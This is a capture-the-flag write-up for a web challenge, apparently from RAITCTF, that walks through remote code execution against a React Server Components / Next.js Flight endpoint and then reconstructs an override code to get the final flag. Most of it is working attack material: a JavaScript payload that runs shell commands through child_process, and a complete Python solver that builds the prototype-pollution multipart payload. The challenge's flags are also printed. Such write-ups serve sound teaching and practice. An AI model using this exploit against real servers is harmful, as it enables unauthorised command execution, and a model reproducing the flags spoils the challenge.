- **Category:** Web
- **Points:** 400
- **Target:** `16.112.223.94:5555` (`http://16.112.223.94:5555/`)
- **Final flag:**


## Step 1 — Reconnaissance
  
Check the exposed service:
  
```bash
curl -i http://16.112.223.94:5555/
```
  
The server has an unusual `POST /` handler:
  
```bash
curl -i -X POST http://16.112.223.94:5555/
```
  
Response:
  
```json
{"error":"Unauthorized","message":"Invalid credentials or request format."}
```
  
`OPTIONS /` confirms `POST` is allowed.
  
## Step 2 — Exploit the React2Shell endpoint
  
The exploit payload is a multipart form with fields `0`, `1`, and `2`. Field `0` must include a valid Flight reply envelope. The injected JavaScript runs as the `occupant` user and leaks command output by throwing a `NEXT_REDIRECT` error whose `digest` is parsed by the server.
  
### Proof of concept
  
The command output is base64-encoded to safely fit in the redirect digest:
  
```javascript
var cp = process.mainModule.require('child_process');
var out = cp.execSync('id').toString();
var b64 = Buffer.from(out).toString('base64');
throw Object.assign(new Error('NEXT_REDIRECT'), {
  digest: 'NEXT_REDIRECT;push;/login?a=' + b64 + ';307;'
});
```
  
A successful exploit returns `303 See Other` with a response similar to:
  
```json
{"status":"REDIRECT","destination":"/dashboard","leaked_data":"BASE64_OUTPUT"}
```
  
### Ready-to-run solver

Save this script as containment-breach-exploit.py
```py
#!/usr/bin/env python3
"""Minimal exploit helper for Containment Breach (16.112.223.94:5555).
  
Usage:
    python3 containment-breach-exploit.py 'id'
    python3 containment-breach-exploit.py 'cat /app/final_flag.txt'
    python3 containment-breach-exploit.py '/usr/local/bin/lockdown_override BREACH-7-CORE-OVERRIDE-9F2A'
"""
from __future__ import annotations
  
import base64
import json
import sys
import urllib.error
import urllib.request
  
TARGET = "http://16.112.223.94:5555/"
  
  
def run_command(command: str, timeout: int = 20) -> str:
    # The server passes _prefix to eval(). Build code that executes command,
    # base64-encodes stdout, then throws the expected NEXT_REDIRECT error so
    # the server returns the output in leaked_data.
    command_js = json.dumps(command)
    code = (
        "var cp=process.mainModule.require('child_process');"
        f"var out=cp.execSync({command_js},{{stdio:['ignore','pipe','pipe']}}).toString();"
        "var b64=Buffer.from(out).toString('base64');"
        "throw Object.assign(new Error('NEXT_REDIRECT'),"
        "{digest:'NEXT_REDIRECT;push;/login?a='+b64+';307;'});"
    )
  
    payload = json.dumps(
        {
            "then": "$1:__proto__:then",
            "status": "resolved_model",
            "reason": -1,
            "value": "{\"then\":\"$B1337\"}",
            "_response": {
                "_prefix": code,
                "_chunks": "$Q2",
                "_formData": {"get": "$1:constructor:constructor"},
            },
        }
    )
  
    boundary = "----WebKitFormBoundary7MA4YWxkTrZu0gW"
    parts = [
        ("0", payload),
        ("1", '"$@0"'),
        ("2", "[]"),
    ]
    body = b""
    for name, value in parts:
        body += (
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="{name}"\r\n\r\n'
            f"{value}\r\n"
        ).encode()
    body += f"--{boundary}--\r\n".encode()
  
    class NoRedirect(urllib.request.HTTPRedirectHandler):
        def redirect_request(self, req, fp, code, msg, headers, newurl):
            return None
  
    opener = urllib.request.build_opener(NoRedirect)
    request = urllib.request.Request(
        TARGET,
        data=body,
        method="POST",
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
    )
  
    try:
        response = opener.open(request, timeout=timeout)
        status = response.status
        body_text = response.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        status = exc.code
        body_text = exc.read().decode("utf-8", "replace")
  
    if status != 303:
        raise RuntimeError(f"Exploit failed (HTTP {status}): {body_text[:500]}")
  
    data = json.loads(body_text)
    return base64.b64decode(data["leaked_data"]).decode("utf-8", "replace")
  
  
if __name__ == "__main__":
    cmd = sys.argv[1] if len(sys.argv) > 1 else "id"
    sys.stdout.write(run_command(cmd))
```
  
A minimal helper is stored next to this writeup:
  
```text
containment-breach-exploit.py
```
  
Run it from `/mnt/d/Abhii/hermes`:
  
```bash
python3 containment-breach-exploit.py 'id'
```
  
The script disables redirect following so the `leaked_data` field can be read directly.
  
## Step 3 — Read the occupant record
  
Inside the container, the node process runs as `occupant` (`uid=1001`). List the app directory:
  
```bash
ls -la /app
```
  
Visible files include:
  
```text
-r--r----- 1 occupant occupant 30 /app/final_flag.txt
```
  
Read it:
  
```bash
cat /app/final_flag.txt
```
  
Output:
  
```text
RAITCTF{L3_y0rff_1aPP20226C1}
```
  
This is the **Stage 1 / occupant record**. It is a global flag and is **not** the per-team final flag.
  
The occupancy briefing is also copied to:
  
```text
/opt/breach/README
/opt/breach/manifest/a.frag
/opt/breach/manifest/b.frag
/opt/breach/manifest/c.frag
/opt/breach/manifest/d.frag
```
  
Read it:
  
```bash
cat /opt/breach/README
```
  
Key instructions:
  
```text
STAGE 2 — WARDEN VAULT (SEALED)
  
/usr/local/bin/lockdown_override <OVERRIDE_SEQUENCE>
  
OVERRIDE SEQUENCE FORMAT
  <PREFIX>-<SECTOR>-<ZONE>-<ACTION>-<LOCKDOWN_ID>
```
  
## Step 4 — Reconstruct the override sequence
  
Read the four manifest fragments:
  
```bash
for f in /opt/breach/manifest/*; do
  echo "--- $f"
  cat "$f"
done
```
  
Contents:
  
```text
# Fragment A — PREFIX
MANIFEST FRAGMENT A // PREFIX
prefix = "BREACH"
  
# Fragment B — SECTOR + ZONE
MANIFEST FRAGMENT B // SECTOR + ZONE
sector_id = 7
zone = CORE
  
# Fragment C — ACTION
MANIFEST FRAGMENT C // ACTION
# the console only accepts the imperative form
action = OVERRIDE
  
# Fragment D — LOCKDOWN_ID (base64-encoded)
MANIFEST FRAGMENT D // LOCKDOWN_ID (base64-encoded)
lockdown_id_b64 = "OUYyQQ=="
# decode to recover the 4-char lockdown id
```
  
Decode Fragment D:
  
```bash
echo 'OUYyQQ==' | base64 -d
```
  
Output:
  
```text
9F2A
```
  
Combine the components in the documented order, uppercase, joined by hyphens:
  
```text
BREACH-7-CORE-OVERRIDE-9F2A
```
  
> Important: the decoded lockdown ID is `9F2A`, not `8F2A`.
  
## Step 5 — Unlock the warden vault
  
Run the override console as `occupant`:
  
```bash
/usr/local/bin/lockdown_override BREACH-7-CORE-OVERRIDE-9F2A
```
  
Output:
  
```text
[LOCKDOWN] Override ACCEPTED. Warden control granted (simulated).
RAITCTF{C0N741NM3N7-BR34CH-PGFOxB63QGtrS196KCK2OwOmE0ZNQ1O57GUI9wglnS88xk}
```
  
That per-team value is the final flag.
  
## Final answer
  
```text
RAITCTF{C0N741NM3N7-BR34CH-PGFOxB63QGtrS196KCK2OwOmE0ZNQ1O57GUI9wglnS88xk}
```


![[Pasted image 20261229222937.png]]